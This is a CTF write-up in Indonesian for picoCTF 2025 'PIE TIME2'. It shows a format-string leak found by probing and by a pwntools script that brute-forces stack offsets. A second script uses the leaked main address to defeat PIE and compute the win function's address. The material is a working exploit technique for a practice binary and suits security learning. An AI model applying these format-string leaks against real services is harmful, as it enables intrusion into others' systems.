# picoCTF2025-PIE TIME2

# overview
<img width="646" height="487" alt="image" src="https://github.com/user-attachments/assets/ac9fc3f7-4503-4b05-b39a-0aa6b057b3b6" />

Challenge picoctf ini menyajikan sebuah layanan yang memiliki kerentanan _format string_ dan proteksi lengkap, kita perlu mencari informasi seperti alamat memori program saat berjalan melalui kerentanan _format string_ tersebut dan mendapatkan alamat fungsi win nya.

> [!NOTE]
> Alur pengerjaan challenge ini tidak memanfaatkan source code, jadi akan sedikit repot..

## analysis & exploit
Challenge ini memberikan _binary_ bernama `vuln` dan koneksi ke sebuah server. Exploitasi dilakukan pada _binary_ nya secara lokal dulu. langkah langkah yang aku lakukan :

- Periksa metadata
- Periksa proteksi
- menjalankan file binary

```
┌──[reno@cybersec]──[~/ctf/pwn/pietime2]
└[]> file vuln ; pwn checksec vuln
vuln: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=89c0ed5ed3766d1b85809c2bef48b6f5f0ef9364, for GNU/Linux 3.2.0, not stripped
[*] '/home/reno/ctf/pwn/pietime2/vuln'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
┌──[reno@cybersec]──[~/ctf/pwn/pietime2]
└[]> ./vuln
Enter your name:ambatukyah
ambatukyah
 enter the address to jump to, ex => 0x12345: 0xbabecafe
Segfault Occurred, incorrect address.
```

Observasi:
- proteksi: Aktif semua
- Perilaku permukaan: _binary_ meminta nama, _input_ di cetak ulang lalu _binary_ menyediakan input kedua untuk melompat ke alamat memori yang diinginkan.
- reaksi : _binary_ berhenti dan mencetak _string_ **Segfault Occurred, incorrect address.**

_binary_ menyediakan layanan lompat ke alamat fungsi sesuai yang kita masukkan, ini akan memberikan kita akses ke seluruh alamat memori di _binary_. Namun karena ada proteksi _PIE_ alamat memori tersebut akan terus berubah selama _runtime binary_. jadi aku perlu mencari kerentanan lain yang bisa di manfaatkan untuk membocorkan alamat memori _binary_ selama _runtime_.

aku mencurigai input pertama, karena ia mencetak ulang input ku. itu pola umum untuk kerentanan _format string_. jadi aku coba lakukan pemeriksaan kerentanan tersebut di 
input pertama dengan memasukkan sintaks _format string_ seperti `%p%p`

```
Enter your name:%p%p
0xa7025700xfbad2288
```
Bagus!, _binary_ ini membocorkan alamat memori nya, mengindikasikan adanya kerentanan _format string_. Kerentanan ini bisa ku manfaatkan untuk _leak_ alamat memori seperti alamat fungsi _main_. 

Analisis aku lanjutkan menggunakan **gdb** untuk mencari apakah ada fungsi menarik.

```
pwndbg> info functions
All defined functions:

Non-debugging symbols:
0x0000000000001000  _init
0x00000000000010f0  __cxa_finalize@plt
0x0000000000001100  putchar@plt
0x0000000000001110  puts@plt
0x0000000000001120  fclose@plt
0x0000000000001130  __stack_chk_fail@plt
0x0000000000001140  printf@plt
0x0000000000001150  fgetc@plt
0x0000000000001160  fgets@plt
0x0000000000001170  signal@plt
0x0000000000001180  setvbuf@plt
0x0000000000001190  fopen@plt
0x00000000000011a0  __isoc99_scanf@plt
0x00000000000011b0  exit@plt
0x00000000000011c0  _start
0x00000000000011f0  deregister_tm_clones
0x0000000000001220  register_tm_clones
0x0000000000001260  __do_global_dtors_aux
0x00000000000012a0  frame_dummy
0x00000000000012a9  segfault_handler
0x00000000000012c7  call_functions
0x000000000000136a  win
0x0000000000001400  main
0x0000000000001450  __libc_csu_init
0x00000000000014c0  __libc_csu_fini
0x00000000000014c8  _fini
pwndbg>
```
okey, jelas sekali disini ada fungsi win : `0x000000000000136a  win` dan aku menemukan baris menarik di fungsi tersebut:

```asembbly
0x00000000000013a5 <+47>:    call   0x1190 <fopen@plt>
```
fungsi _win_ memanggil fungsi fopen, pola umum untuk fungsi yang akan membuka sebuah file. file tersebut kemungkinan adalah flag, karena di akhir fungsi, isi file tersebut akan di cetak.

namun fungsi tersebut tidak dipanggil di main sehingga aku tidak akan bisa tahu apa isi file tersebut jika mengandalkan alur normal program. 

kebetulan ada layanan _jump to_ yang disediakan _author_ pada _binary_ ini. 

Rencana:
- Mencari alamat memori dengan memanfaatkan kerentanan _format string_ yang tersedia.
- Menghitung _base address_ _binary_
- Mendapatkan alamat memori _runtime win_

aku akan gunakan alamat _main_ sebagai patokan. karena fungsi main pasti di eksekusi dan alamatnya kemungkinan besar muncul di _stack_. 
alamat statis fungsi _main_ : `0x0000000000001400  main`. 

>[!IMPORTANT]
>Walaupun alamat diacak, 3 digit terakhir nya tetap sama. jika melihat fungsi main `400` maka itu lah yang akan jadi target ku nanti.

setelah menemukan alamat penting tersebut aku membuat skrip python untuk melakukan bruteforce ke file binary agar ia meleak seluruh alamatnya dari index 0 hingga 32. (tidak ada alasan khusus kenapa aku pakai range
ini, biar bagus aja sesuai ukuran byte haha.)

```Python
1 from pwn import *
 2
 3 context.log_level = "error"
 4 elf = context.binary = ELF("./vuln")
 5 print(f"target = {hex(elf.sym.main)}")
 6
 7 for i in range(32):
 8     payload = f"%{i}$p"
 9     io = process("./vuln")
10     io.sendlineafter(b"name:",payload.encode())
11     print(f"indx{i} = {io.recvline().decode()}")
12     io.close()
```
by the way, aku mengeditnya menggunakan nano. jadi maaf jika indentasinya agak buruk. karena aku sedang speedrun jadi tidak ada waktu pakai text editor lain.

berikut resultnya :

<img width="352" height="146" alt="image" src="https://github.com/user-attachments/assets/ed059c4e-7418-4865-b36c-20e6a3db329b" />

di index ke 25 terdapat alamat dengan 3 digit terakhir yang mirip dengan fungsi main di _gdb_. aku melakukan print tepat di _index_ ke 25 dan mencoba memasukkannya ke layanan jump to untuk melakukan fastcheck.

<img width="601" height="155" alt="image" src="https://github.com/user-attachments/assets/da2b7dc5-1ac0-473a-9c23-e25194743764" />

_Nice it works_. alamat tersebut valid dan fungsi main nya lompat ke main itu sendiri. tanpa _error_. sekarang saat nya menghitung base address. aku melanjutkan skrip dengan menyimpan data leak address main tadi dan 
menghitungnya.
```Python
 1 from pwn import *
 2
 3 context.log_level = "error"
 4 elf = context.binary = ELF("./vuln")
 5 '''
 6 leaker stack address
 7 for i in range(32):
 8     payload = f"%{i}$p"
 9     io = process("./vuln")
10     io.sendlineafter(b"name:",payload.encode())
11     print(f"indx{i} = {io.recvline().decode()}")
12     io.close()
13 '''
14 payload = f"%25$p"
15
16 io = process("./vuln")
17 io.sendlineafter(b"name:",payload.encode())
18
19 leak_main = io.recvline().decode()
20 elf.address = int(leak_main,16) - elf.sym.main
21 print(hex(elf.sym.win))
22 io.interactive()
23
24
```
result : 
<img width="596" height="154" alt="image" src="https://github.com/user-attachments/assets/719d5fc4-2eae-44bd-983e-0db9da227d1a" />

lihat? 3 digit terakhir dari fungsi win yang aku dapat adalah `36a` dan yang ada di gdb tadi juga `36a` ini valid, dan di foto itu juga sudah jadi buktinya. saat aku mendapat flag ini waktu instance tinggal 50 detik
jadi aku segera kembali ke pico ctf dan mengganti target ku dari process file menjadi remote koneksi ke server untuk mendapatkan flag asli. 

foto di bawah ini adalah instance ke 2, karena write up ini dibuat setelah aku solve. 

<img width="622" height="137" alt="image" src="https://github.com/user-attachments/assets/1d722001-7442-4a2d-93f3-4545443df6cb" />

aku ga tau kenapa aku masang tanda tangan disitu, tapi okelah. solve dalam 14 menit dan 45 detik. ini masih lama banget sih hem. at least no source code, no ai. 

flag : **picoCTF{...........OMagA_REdacTed..........}**
